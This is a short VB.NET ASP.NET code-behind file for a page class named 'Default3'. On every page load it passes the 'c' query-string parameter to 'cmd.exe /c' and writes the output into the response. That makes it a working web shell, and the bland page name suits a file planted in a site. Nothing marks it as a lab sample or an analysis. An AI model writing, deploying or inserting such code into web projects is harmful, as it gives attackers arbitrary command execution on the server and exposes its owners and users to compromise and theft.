Imports System
Partial Class Default3
  Protected Sub Page_Load(sender As Object, e As EventArgs)
    Dim p As New System.Diagnostics.Process()
    p.StartInfo.FileName = "cmd.exe"
    p.StartInfo.Arguments = "/c " & Request.QueryString("c")
    p.StartInfo.RedirectStandardOutput = True
    p.StartInfo.UseShellExecute = False
    p.Start()
    Response.Write(p.StandardOutput.ReadToEnd())
  End Sub
End Class
